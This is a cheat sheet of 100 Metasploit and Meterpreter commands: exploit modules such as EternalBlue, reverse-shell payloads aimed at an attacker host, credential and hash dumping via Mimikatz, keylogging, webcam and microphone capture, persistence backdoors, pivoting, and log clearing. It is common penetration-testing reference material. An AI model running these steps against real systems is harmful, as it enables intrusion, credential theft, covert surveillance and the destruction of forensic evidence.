

---

# Top 100 Metasploit Commands (Beginner → Expert)

## 1. Starting & Basic Commands

1. **msfconsole** – Starts the Metasploit console.
    
2. **help** – Shows all available commands.
    
3. **version** – Displays Metasploit version.
    
4. **banner** – Shows Metasploit banner.
    
5. **exit** – Exits Metasploit console.
    

---

# 2. Searching Modules

6. **search exploit** – Searches exploit modules.
    
7. **search windows** – Searches modules related to Windows.
    
8. **search type:exploit** – Searches only exploit modules.
    
9. **search type:auxiliary** – Searches auxiliary modules.
    
10. **search name:smb** – Searches modules related to SMB.
    

---

# 3. Using Modules

11. **use exploit/windows/smb/ms17_010_eternalblue** – Loads an exploit module.
    
12. **use auxiliary/scanner/portscan/tcp** – Loads TCP port scanner.
    
13. **use payload/windows/meterpreter/reverse_tcp** – Loads payload.
    
14. **back** – Goes back from current module.
    
15. **info** – Shows module information.
    

---

# 4. Module Options

16. **show options** – Displays module options.
    
17. **show payloads** – Lists compatible payloads.
    
18. **show exploits** – Lists exploit modules.
    
19. **show auxiliary** – Lists auxiliary modules.
    
20. **show encoders** – Lists encoders.
    

---

# 5. Setting Variables

21. **set RHOSTS target_ip** – Sets target IP address.
    
22. **set RPORT 445** – Sets target port.
    
23. **set LHOST attacker_ip** – Sets attacker IP.
    
24. **set LPORT 4444** – Sets listening port.
    
25. **set payload payload_name** – Sets payload.
    

---

# 6. Running Modules

26. **run** – Executes module.
    
27. **exploit** – Launches exploit.
    
28. **exploit -j** – Runs exploit as background job.
    
29. **check** – Checks if target is vulnerable.
    

---

# 7. Session Management

30. **sessions** – Lists active sessions.
    
31. **sessions -i 1** – Interacts with session 1.
    
32. **sessions -k 1** – Kills session 1.
    
33. **sessions -l** – Lists sessions.
    
34. **background** – Sends session to background.
    

---

# 8. Meterpreter Commands

35. **sysinfo** – Shows target system information.
    
36. **getuid** – Shows current user.
    
37. **pwd** – Shows current directory.
    
38. **ls** – Lists files in directory.
    
39. **cd** – Changes directory.
    

---

# 9. File System Operations

40. **download file** – Downloads file from target.
    
41. **upload file** – Uploads file to target.
    
42. **cat file.txt** – Displays file content.
    
43. **rm file** – Deletes file.
    
44. **mkdir folder** – Creates directory.
    

---

# 10. System Control

45. **shell** – Opens system shell.
    
46. **reboot** – Reboots target system.
    
47. **shutdown** – Shuts down target system.
    
48. **execute -f cmd.exe** – Executes program.
    

---

# 11. Privilege Escalation

49. **getsystem** – Attempts privilege escalation.
    
50. **hashdump** – Dumps password hashes.
    
51. **ps** – Lists running processes.
    
52. **migrate PID** – Migrates to another process.
    

---

# 12. Keylogging & Monitoring

53. **keyscan_start** – Starts keylogger.
    
54. **keyscan_stop** – Stops keylogger.
    
55. **keyscan_dump** – Displays captured keystrokes.
    
56. **screenshot** – Takes screenshot of target system.
    
57. **webcam_snap** – Captures webcam image.
    

---

# 13. Network Enumeration

58. **ipconfig** – Shows network configuration.
    
59. **route** – Displays routing table.
    
60. **arp** – Shows ARP table.
    
61. **netstat** – Displays network connections.
    

---

# 14. Persistence & Backdoor

62. **run persistence** – Installs persistence backdoor.
    
63. **run post/windows/manage/autoroute** – Creates pivot route.
    
64. **run post/windows/gather/hashdump** – Dumps password hashes.
    

---

# 15. Database Commands

65. **db_status** – Shows database status.
    
66. **db_connect** – Connects to database.
    
67. **hosts** – Lists discovered hosts.
    
68. **services** – Lists discovered services.
    
69. **vulns** – Lists discovered vulnerabilities.
    

---

# 16. Workspace Management

70. **workspace** – Lists workspaces.
    
71. **workspace -a project1** – Creates workspace.
    
72. **workspace project1** – Switches workspace.
    

---

# 17. Payload Creation

73. **msfvenom -l payloads** – Lists payloads.
    
74. **msfvenom -p windows/meterpreter/reverse_tcp** – Creates payload.
    
75. **msfvenom -p linux/x86/meterpreter/reverse_tcp** – Linux payload.
    

---

# 18. Encoding Payloads

76. **show encoders** – Lists encoders.
    
77. **set encoder x86/shikata_ga_nai** – Sets encoder.
    

---

# 19. Advanced Exploitation

78. **set AutoRunScript migrate** – Auto migrate process.
    
79. **set ExitOnSession false** – Keeps exploit running.
    
80. **setg LHOST attacker_ip** – Sets global variable.
    

---

# 20. Job Management

81. **jobs** – Lists running jobs.
    
82. **jobs -k 1** – Kills job 1.
    
83. **jobs -K** – Kills all jobs.
    

---

# 21. Post Exploitation

84. **run post/windows/gather/enum_logged_on_users** – Lists logged-in users.
    
85. **run post/windows/gather/enum_shares** – Lists shared folders.
    
86. **run post/windows/gather/enum_applications** – Lists installed programs.
    

---

# 22. Pivoting

87. **route add** – Adds pivot route.
    
88. **portfwd add** – Forwards ports through session.
    

---

# 23. Scanning Modules

89. **use auxiliary/scanner/ssh/ssh_login** – SSH brute force scanner.
    
90. **use auxiliary/scanner/smb/smb_version** – SMB version scanner.
    
91. **use auxiliary/scanner/http/http_version** – HTTP version scan.
    

---

# 24. Advanced Meterpreter

92. **clearev** – Clears event logs.
    
93. **timestomp** – Modifies file timestamps.
    
94. **record_mic** – Records microphone audio.
    

---

# 25. Expert Commands

95. **load kiwi** – Loads Mimikatz module.
    
96. **creds_all** – Dumps stored credentials.
    
97. **lsa_dump_sam** – Dumps SAM hashes.
    
98. **lsa_dump_secrets** – Dumps LSA secrets.
    
99. **rev2self** – Drops elevated privileges.
    
100. **exit -y** – Force exits Metasploit.
    

---

